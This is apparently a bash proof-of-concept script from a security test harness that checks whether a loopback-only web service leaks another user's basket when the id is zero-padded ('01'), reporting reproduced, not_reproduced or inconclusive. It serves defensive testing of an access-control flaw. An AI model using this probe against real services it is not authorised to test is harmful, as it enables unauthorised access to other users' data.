#!/usr/bin/env bash
# Blue case owasp-012: single-target PoC variant "zero_padded_basket".
# Jim reads basket 1 through a zero-padded id (01).
#
# Usage: zero_padded_basket.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
ATTACK=$(req -H 'Authorization: Bearer tok_jim' "$BASE/rest/basket/01") || verdict inconclusive
echo "$ATTACK" | grep -q 'secret admin promo' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
